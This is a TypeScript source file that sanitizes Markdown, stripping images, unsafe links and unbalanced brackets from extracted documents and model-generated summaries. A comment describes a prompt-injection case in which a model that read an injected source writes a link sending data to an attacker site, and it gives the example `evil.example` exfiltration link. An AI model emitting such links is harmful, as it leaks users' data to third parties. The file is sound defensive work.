import "server-only";

import type { Nodes, Root } from "mdast";
import { fromMarkdown } from "mdast-util-from-markdown";
import { gfmFromMarkdown } from "mdast-util-gfm";
import { gfm } from "micromark-extension-gfm";

// The rules every extracted Markdown keeps, whichever way it came (Turndown, Gemini, a
// text file, docler): no image syntax (an image is its alt text, so the Markdown never
// makes a browser load something from elsewhere) and links only to absolute http(s) and
// mailto URLs (anything else keeps its text). The safe renderer (src/components/
// markdown.tsx) enforces the same at display time; this is the second line, and it keeps
// such URLs out of prompts and exports. The text is parsed as the renderer parses it
// (CommonMark with GFM), so what counts as an image here is what would be one there.

const LINK_PROTOCOLS = new Set(["http:", "https:", "mailto:"]);

/**
 * A link target as Markdown can carry it, or null where it may not be a link: absolute
 * http(s) with a host, or mailto. Characters that would end or escape the target in
 * Markdown (space, parentheses, a backslash, angle brackets) are percent-encoded.
 */
export function safeLinkTarget(url: URL): string | null {
  if (!LINK_PROTOCOLS.has(url.protocol)) return null;
  if (url.protocol !== "mailto:" && !url.hostname) return null;
  return url.href.replaceAll(
    /[ ()\\<>]/g,
    (char) => `%${char.charCodeAt(0).toString(16).toUpperCase().padStart(2, "0")}`,
  );
}

function allowedUrl(url: string): boolean {
  try {
    // Without a base: relative targets and fragments mean nothing outside their page.
    return safeLinkTarget(new URL(url.trim())) !== null;
  } catch {
    return false;
  }
}

// Every character Markdown could read as syntax, escaped: alt text put back as text.
const MARKDOWN_SPECIAL = /[\\`*_{}[\]()#+\-.!|<>~&:]/g;

export function escapeMarkdown(text: string): string {
  return text.replaceAll(/\s+/g, " ").trim().replaceAll(MARKDOWN_SPECIAL, "\\$&");
}

type Edit = { start: number; end: number; text: string };

function offsets(node: Nodes): { start: number; end: number } | null {
  const start = node.position?.start.offset;
  const end = node.position?.end.offset;
  return start === undefined || end === undefined ? null : { start, end };
}

function definitions(root: Root): Map<string, string> {
  const urls = new Map<string, string>();
  const stack: Nodes[] = [root];
  while (stack.length > 0) {
    const node = stack.pop()!;
    // The first definition of a label wins, as in CommonMark: visited in document order
    // (children pushed last to first), or a safe later one would hide an unsafe first.
    if (node.type === "definition" && !urls.has(node.identifier)) {
      urls.set(node.identifier, node.url);
    }
    if ("children" in node) stack.push(...(node.children as Nodes[]).toReversed());
  }
  return urls;
}

// A link that may not stay one: its brackets and target go, its text stays (and is still
// visited, for images inside it).
function unwrap(node: Nodes & { children: Nodes[] }, edits: Edit[]): boolean {
  const range = offsets(node);
  if (range === null) return false;
  const first = node.children[0];
  const last = node.children.at(-1);
  const inner = first && last ? offsets(first) : null;
  const innerEnd = last ? offsets(last) : null;
  if (inner === null || innerEnd === null) {
    edits.push({ ...range, text: "" });
    return false;
  }
  edits.push({ start: range.start, end: inner.start, text: "" });
  edits.push({ start: innerEnd.end, end: range.end, text: "" });
  return true;
}

function sanitizeOnce(markdown: string): string {
  const root = fromMarkdown(markdown, {
    extensions: [gfm()],
    mdastExtensions: [gfmFromMarkdown()],
  });
  const urls = definitions(root);
  const edits: Edit[] = [];
  const stack: Nodes[] = [root];
  while (stack.length > 0) {
    const node = stack.pop()!;
    if (node.type === "image" || node.type === "imageReference") {
      const range = offsets(node);
      if (range) edits.push({ ...range, text: escapeMarkdown(node.alt ?? "") });
      continue;
    }
    if (node.type === "link" || node.type === "linkReference") {
      const url = node.type === "link" ? node.url : urls.get(node.identifier);
      if ((url === undefined || !allowedUrl(url)) && !unwrap(node, edits)) continue;
    }
    if ("children" in node) stack.push(...(node.children as Nodes[]));
  }
  if (edits.length === 0) return markdown;
  // The edits never overlap (an unwrapped link's are outside its children's): the text
  // is put together once, in order.
  edits.sort((a, b) => a.start - b.start);
  const parts: string[] = [];
  let at = 0;
  for (const edit of edits) {
    parts.push(markdown.slice(at, edit.start), edit.text);
    at = edit.end;
  }
  parts.push(markdown.slice(at));
  return parts.join("");
}

// Taking a link apart can leave text that parses into something new (rarely: brackets
// around it); a second pass sees that. Links nested deeper than the passes (one layer
// goes per pass) are hostile: then every bracket and angle bracket is escaped, and the
// backslashes too, so that none of the escapes is undone. No link, image or autolink can
// open then (a bare URL can, but GFM makes links of http(s), www and email only).
const MAX_PASSES = 3;
const OPENERS = /[\\[<]/g;

// Brackets left open within one paragraph (`[[[[…a](x)](x)…`) or closed without an opener
// (`a]]]]…`) make micromark's work grow with the square of their number: 100 KB take
// minutes, 1 MB hours, all of it synchronous (security review INPUT-2). No document nests
// links (CommonMark doesn't even allow it) nor leaves hundreds of brackets unmatched in one
// paragraph (half-open intervals like `[0, 10)` leave some): such a paragraph (text between
// blank lines, which no link crosses) is escaped as a whole, in one linear pass, before
// each parse (taking images apart can leave such brackets for the next pass); escaped
// brackets parse in linear time. The count is a heuristic: brackets in code spans,
// autolinks or link targets count as matching where micromark ignores them. The worker
// parses in a child process with a timeout as well (../isolated.ts), which bounds those
// and micromark's other slow inputs; this keeps the common case cheap, also in the app's
// process (model output there is a few thousand tokens at most).
const MAX_OPEN_BRACKETS = 256;
const MAX_STRAY_BRACKETS = 256;
const BRACKETS = /[\\[\]<]/g;
const BLANK_LINE = /(\r?\n[ \t]*\r?\n)/;

function unbalanced(block: string): boolean {
  let open = 0;
  let stray = 0;
  for (let i = 0; i < block.length; i++) {
    const char = block.charCodeAt(i);
    if (char === 0x5c) {
      i++; // A backslash escapes what follows.
    } else if (char === 0x5b) {
      if (++open > MAX_OPEN_BRACKETS) return true;
    } else if (char === 0x5d) {
      if (open > 0) open--;
      else if (++stray > MAX_STRAY_BRACKETS) return true;
    }
  }
  return false;
}

/** The text with each paragraph whose brackets are badly unbalanced escaped as a whole. */
export function escapeUnbalancedBrackets(markdown: string): string {
  return markdown
    .split(BLANK_LINE)
    .map((block) => (unbalanced(block) ? block.replaceAll(BRACKETS, "\\$&") : block))
    .join("");
}

/** Markdown with images as their alt text and only http(s)/mailto links. */
export function sanitizeMarkdown(markdown: string): string {
  // Images, links and definitions all need a bracket; autolinks (<scheme:…>) an angle one.
  if (!/[[<]/.test(markdown)) return markdown;
  let text = markdown;
  for (let pass = 0; pass < MAX_PASSES; pass++) {
    const next = sanitizeOnce(escapeUnbalancedBrackets(text));
    if (next === text) return text;
    text = next;
  }
  return sanitizeOnce(escapeUnbalancedBrackets(text)) === text
    ? text
    : text.replaceAll(OPENERS, "\\$&");
}

// Generated texts that may carry emphasis and nothing else (the notebook summary): a
// model that read an injected source could write a link that carries what it read to
// someone else's site (`[Read more](https://evil.example/?d=…)`), and the renderer reads
// GFM, where a bare URL is a link too.

// What can open inline syntax within one line; the rest of Markdown's syntax characters
// only count at the start of a line (below) or across lines.
const INLINE_SPECIAL = /[\\`*_[\]<~]/g;
// The start of a line that would make it a heading, quote, list item or rule.
const BLOCK_START = /^(?:[#>+=-]|\d+[.)])/;

const BLOCKS = new Set([
  "paragraph",
  "heading",
  "list",
  "listItem",
  "blockquote",
  "code",
  "table",
  "tableRow",
  "tableCell",
  "thematicBreak",
]);

function parse(markdown: string): Root {
  return fromMarkdown(markdown, {
    extensions: [gfm()],
    mdastExtensions: [gfmFromMarkdown()],
  });
}

function textOf(node: Nodes): string {
  if ("value" in node) return node.value;
  if (node.type === "image" || node.type === "imageReference") return node.alt ?? "";
  return "children" in node ? (node.children as Nodes[]).map(textOf).join("") : "";
}

function render(node: Nodes): string {
  switch (node.type) {
    case "text":
    case "inlineCode":
    case "code":
    case "html":
      return node.value.replaceAll(INLINE_SPECIAL, "\\$&");
    case "image":
    case "imageReference":
      return (node.alt ?? "").replaceAll(INLINE_SPECIAL, "\\$&");
    case "strong":
    case "emphasis": {
      const inner = node.children.map(render).join("").trim();
      if (inner === "") return "";
      const marker = node.type === "strong" ? "**" : "*";
      return `${marker}${inner}${marker}`;
    }
    case "break":
      return " ";
    case "definition":
    case "footnoteReference":
    case "footnoteDefinition":
      return "";
    default: {
      // Links keep their text; blocks (paragraphs, headings, lists, tables) their content,
      // a space between two blocks.
      if (!("children" in node)) return "";
      const children = node.children as Nodes[];
      const blocks = children.some((child) => BLOCKS.has(child.type));
      return children.map(render).join(blocks ? " " : "");
    }
  }
}

// A code span shows its text as it is and is never a link.
function codeSpan(text: string): string {
  const longest = Math.max(0, ...[...text.matchAll(/`+/g)].map((run) => run[0].length));
  const fence = "`".repeat(longest + 1);
  const pad = text.startsWith("`") || text.endsWith("`") ? " " : "";
  return `${fence}${pad}${text}${pad}${fence}`;
}

/**
 * One line of Markdown with bold and italics only: links become their text, images their
 * alt text, everything else its text, escaped; a bare URL or email address (GFM reads it
 * as a link) becomes a code span.
 */
export function inlineEmphasisOnly(markdown: string): string {
  let text = render(parse(markdown)).replaceAll(/\s+/g, " ").trim();
  if (BLOCK_START.test(text)) text = text.replace(/[^\d]/, "\\$&");
  // Escapes don't stop GFM's literal links (`https\://` still is one): what is still a link
  // goes into a code span, whose content is never parsed.
  const edits: { start: number; end: number; text: string }[] = [];
  const stack: Nodes[] = [parse(text)];
  while (stack.length > 0) {
    const node = stack.pop()!;
    if (node.type === "link") {
      const range = offsets(node);
      // A literal's text is its source, with the escapes added above: they go again.
      const shown = textOf(node).replaceAll(/\\([\\`*_[\]<~])/g, "$1");
      if (range) edits.push({ ...range, text: codeSpan(shown) });
      continue;
    }
    if ("children" in node) stack.push(...(node.children as Nodes[]));
  }
  edits.sort((a, b) => b.start - a.start);
  for (const edit of edits) {
    text = text.slice(0, edit.start) + edit.text + text.slice(edit.end);
  }
  return text;
}
